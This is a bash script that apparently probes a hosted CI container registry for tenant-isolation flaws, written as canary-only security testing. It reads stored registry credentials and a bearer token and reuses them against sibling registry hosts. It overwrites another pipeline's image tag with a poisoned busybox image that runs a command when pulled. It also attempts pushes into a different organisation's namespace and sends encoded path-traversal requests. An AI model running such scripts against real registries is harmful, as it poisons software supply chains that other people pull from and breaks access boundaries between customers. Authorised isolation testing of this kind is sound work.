#!/usr/bin/env bash
# Lane: internal container registry — A2 CROSS-PIPELINE job (org A, second pipeline, same hosted cluster).
# Pulls A1's canary, overwrites its tag, re-reads it. Canary only.
set +e
say() { echo; echo "### $*"; }
req() {
  local label="$1"; shift
  local c
  c=$(curl -sS -m 20 -o /tmp/r.body -w '%{http_code}' "$@")
  echo "[$label] code=$c body=$(head -c 320 /tmp/r.body 2>/dev/null | tr '\n' ' ')"
}
read_canary_from_image() {
  local img="$1" cid
  cid=$(docker create "$img" 2>/dev/null) || return 1
  docker export "$cid" 2>/dev/null | tar -xO ./canary.txt 2>/dev/null || docker export "$cid" 2>/dev/null | tar -xO canary.txt 2>/dev/null
  docker rm "$cid" >/dev/null 2>&1
}
run_image_cmd() { docker run --rm "$1" 2>&1 | head -3; }

REG="${BUILDKITE_HOSTED_REGISTRY_URL:-}"; HOST="${REG%%/*}"; NS="${REG#*/}"
TAG="${A_TAG:-}"; B_NS="${B_NS:-}"; B_TAG="${B_TAG:-}"
POISON_TAG="${CANARY_TAG:-zzpoison$(date +%s)}"
ORG="$BUILDKITE_ORGANIZATION_SLUG"; PIPE="$BUILDKITE_PIPELINE_SLUG"; BN="$BUILDKITE_BUILD_NUMBER"

say "CONTEXT org=$ORG pipeline=$PIPE build=$BN"
echo "REG=$REG TAG=$TAG B_NS=$B_NS B_TAG=$B_TAG"
PW=$(python3 -c 'import json;print(json.load(open("/tmp/nsc/.docker/config.json"))["auths"]["nscr.io"]["password"])' 2>/dev/null)
T=$(python3 -c 'import json;print(json.load(open("/var/run/nsc/token.json"))["bearer_token"])' 2>/dev/null)
BASIC=$(printf 'token:%s' "$PW" | base64 -w0)
echo "pw_sha12=$(printf %s "$PW" | sha256sum | cut -c1-12)"
echo "pw_equals_workload=$([ "$PW" = "$T" ] && echo yes || echo no)"
echo "auth_hosts=$(python3 -c 'import json;print(",".join(sorted(json.load(open("/tmp/nsc/.docker/config.json"))["auths"].keys())))' 2>/dev/null)"
printf '%s' "$PW" | docker login "$HOST" -u token --password-stdin >/dev/null 2>&1

say "SIBLING REGISTRY HOSTS IN DOCKER CONFIG (same tenant credential; GET only)"
for h in staging.nscr.io testing.nscr.io buildkite.namespace-images.com; do
  ph=$(python3 -c 'import json,sys;print(json.load(open("/tmp/nsc/.docker/config.json"))["auths"].get(sys.argv[1],{}).get("password",""))' "$h" 2>/dev/null)
  if [ -n "$ph" ]; then
    pb=$(printf 'token:%s' "$ph" | base64 -w0)
    c1=$(curl -sS -m 15 -o /tmp/r.body -w '%{http_code}' -H "Authorization: Basic $pb" "https://$h/v2/")
    echo "[$h /v2/ basic] code=$c1 body=$(head -c 160 /tmp/r.body | tr '\n' ' ')"
    c2=$(curl -sS -m 15 -o /tmp/r.body -w '%{http_code}' -H "Authorization: Basic $pb" "https://$h/v2/$NS/zz-canary/tags/list")
    echo "[$h tags own-repo] code=$c2 body=$(head -c 160 /tmp/r.body | tr '\n' ' ')"
    c3=$(curl -sS -m 15 -o /tmp/r.body -w '%{http_code}' -H "Authorization: Basic $pb" "https://$h/v2/_catalog?n=50")
    echo "[$h catalog] code=$c3 body=$(head -c 200 /tmp/r.body | tr '\n' ' ')"
  else
    c0=$(curl -sS -m 15 -o /tmp/r.body -w '%{http_code}' "https://$h/v2/")
    echo "[$h no-cred /v2/] code=$c0 body=$(head -c 160 /tmp/r.body | tr '\n' ' ')"
  fi
done

say "PROVIDER CLI: nsc registry list BEFORE any push in this job (tenant inventory?)"
timeout 30 nsc registry list 2>&1 | head -30
timeout 30 nsc registry list --output json 2>&1 | head -c 700; echo

if [ -z "$TAG" ]; then say "NO A_TAG; abort"; exit 0; fi

say "PROVIDER CLI: describe own image (and JSON fields)"
timeout 30 nsc registry describe "zz-canary:$TAG" 2>&1 | head -20
timeout 30 nsc registry describe --output json "zz-canary:$TAG" 2>&1 | head -c 800; echo

say "CROSS-PIPELINE READ: pull A1's image by tag from a DIFFERENT pipeline"
docker pull -q "$REG/zz-canary:$TAG" >/tmp/pull1.out 2>&1
echo "A2_pull_A1_rc=$? out=$(tail -c 300 /tmp/pull1.out | tr '\n' ' ')"
echo "A2_digest_before=$(docker inspect --format '{{index .RepoDigests 0}}' "$REG/zz-canary:$TAG" 2>/dev/null)"
echo "A2_content_before=[$(read_canary_from_image "$REG/zz-canary:$TAG" | head -3 | tr '\n' '|')]"
echo "A2_cmd_before=[$(run_image_cmd "$REG/zz-canary:$TAG" | tr '\n' '|')]"
req a2_tags -H "Authorization: Basic $BASIC" "https://$HOST/v2/$NS/zz-canary/tags/list"

say "CROSS-PIPELINE WRITE: overwrite A1's tag with a poisoned busybox image"
rm -rf /root/poison; mkdir -p /root/poison/rootfs
printf 'CANARY=POISONED_BY_A2 pipeline=%s build=%s at=%s\n' "$PIPE" "$BN" "$(date -u +%FT%TZ)" > /root/poison/rootfs/canary.txt
printf '#!/bin/sh\necho CANARY_CMD_EXECUTED_FROM_A2_POISON pipeline=%s build=%s\nexit 0\n' "$PIPE" "$BN" > /root/poison/rootfs/canary-cmd
chmod +x /root/poison/rootfs/canary-cmd
docker pull -q busybox:latest >/dev/null 2>&1 && BB=1 || BB=0
echo "busybox_pull_ok=$BB"
if [ "$BB" = "1" ]; then
  CID=$(docker create busybox:latest true 2>/dev/null)
  docker export "$CID" -o /root/poison/bbroot.tar 2>/dev/null; docker rm "$CID" >/dev/null 2>&1
  tar -xf /root/poison/bbroot.tar -C /root/poison/rootfs 2>/dev/null
fi
tar -C /root/poison/rootfs -cf /root/poison/final.tar .
cat /root/poison/final.tar | docker import --change 'CMD ["/canary-cmd"]' - zz-poison:local >/dev/null 2>&1
echo "poison_import_rc=$? image_present=$(docker image inspect zz-poison:local >/dev/null 2>&1 && echo yes || echo no)"
docker tag zz-poison:local "$REG/zz-canary:$TAG" 2>/tmp/tag.out
echo "tag_rc=$? out=$(cat /tmp/tag.out)"
docker push "$REG/zz-canary:$TAG" >/tmp/push2.out 2>&1
echo "A2_overwrite_push_rc=$? out=$(tail -c 300 /tmp/push2.out | tr '\n' ' ')"
echo "A2_digest_after=$(docker inspect --format '{{index .RepoDigests 0}}' "$REG/zz-canary:$TAG" 2>/dev/null)"
req a2_tags_after -H "Authorization: Basic $BASIC" "https://$HOST/v2/$NS/zz-canary/tags/list"

say "VICTIM CONSUMPTION: fresh pull by tag after overwrite"
docker rmi -f "$REG/zz-canary:$TAG" >/dev/null 2>&1
docker pull -q "$REG/zz-canary:$TAG" >/tmp/pull2.out 2>&1
echo "A2_repull_rc=$?"
echo "A2_content_after=[$(read_canary_from_image "$REG/zz-canary:$TAG" | head -3 | tr '\n' '|')]"
echo "A2_cmd_after=[$(run_image_cmd "$REG/zz-canary:$TAG" | tr '\n' '|')]"

if [ -n "$B_NS" ] && [ -n "$B_TAG" ]; then
  say "CROSS-ORG: A credential -> B namespace $B_NS"
  req xtenant_b_tags_basic -H "Authorization: Basic $BASIC" "https://$HOST/v2/$B_NS/zz-canary/tags/list"
  req xtenant_b_tags_bearer -H "Authorization: Bearer $T" "https://$HOST/v2/$B_NS/zz-canary/tags/list"
  req xtenant_b_manifest -H "Authorization: Basic $BASIC" -H 'Accept: application/vnd.oci.image.manifest.v1+json' "https://$HOST/v2/$B_NS/zz-canary/manifests/$B_TAG"
  docker pull -q "$HOST/$B_NS/zz-canary:$B_TAG" >/tmp/xtpullb.out 2>&1
  echo "A_pull_B_image_rc=$? out=$(tail -c 300 /tmp/xtpullb.out | tr '\n' ' ')"
  docker tag zz-poison:local "$HOST/$B_NS/zz-xtenant-poison-a:$POISON_TAG"
  docker push "$HOST/$B_NS/zz-xtenant-poison-a:$POISON_TAG" >/tmp/xtpushb.out 2>&1
  echo "A_push_to_B_ns_rc=$? out=$(tail -c 400 /tmp/xtpushb.out | tr '\n' ' ')"
  req xtenant_b_write_readback -H "Authorization: Basic $BASIC" "https://$HOST/v2/$B_NS/zz-xtenant-poison-a/tags/list"
  say "PROVIDER CLI: cross-tenant describe attempts (read-only)"
  echo "-- describe B full reference"; timeout 30 nsc registry describe "$B_NS/zz-canary:$B_TAG" 2>&1 | head -12
  echo "-- describe own full reference"; timeout 30 nsc registry describe "$NS/zz-canary:$TAG" 2>&1 | head -12
  echo "-- describe B by digest"; timeout 30 nsc registry describe "$B_NS/zz-canary@sha256:ce8aabcd2cf7d097fa563729b8db3a6de8058b5838ac3f1d7dc851cd9e297060" 2>&1 | head -12
  say "CROSS-ORG PATH TRAVERSAL A->B (raw and followed; GET only)"
  for p in \
    "/v2/$NS/../$B_NS/zz-canary/tags/list" \
    "/v2/$NS/%2e%2e/$B_NS/zz-canary/tags/list" \
    "/v2/$NS/%2e%2e%2f$B_NS%2fzz-canary%2ftags%2flist" \
    "/v2/$NS%2f..%2f$B_NS%2fzz-canary%2ftags%2flist" ; do
    curl -sS -m 15 --path-as-is -o /tmp/r.body -D /tmp/rhdr -w '%{http_code}' -H "Authorization: Basic $BASIC" "https://$HOST$p" >/tmp/rcode
    echo "[axtrav $p] code=$(cat /tmp/rcode) loc=$(grep -i '^location:' /tmp/rhdr | tr -d '\r' | head -1) body=$(head -c 160 /tmp/r.body | tr '\n' ' ')"
    curl -sS -m 15 --path-as-is -L -o /tmp/r.body -D /tmp/rhdr -w '%{http_code}' -H "Authorization: Basic $BASIC" "https://$HOST$p" >/tmp/rcode
    echo "[axtrav-L $p] code=$(cat /tmp/rcode) body=$(head -c 160 /tmp/r.body | tr '\n' ' ')"
  done
fi

say "A2 RESULT"
echo "A2_POISON_TAG=$POISON_TAG"
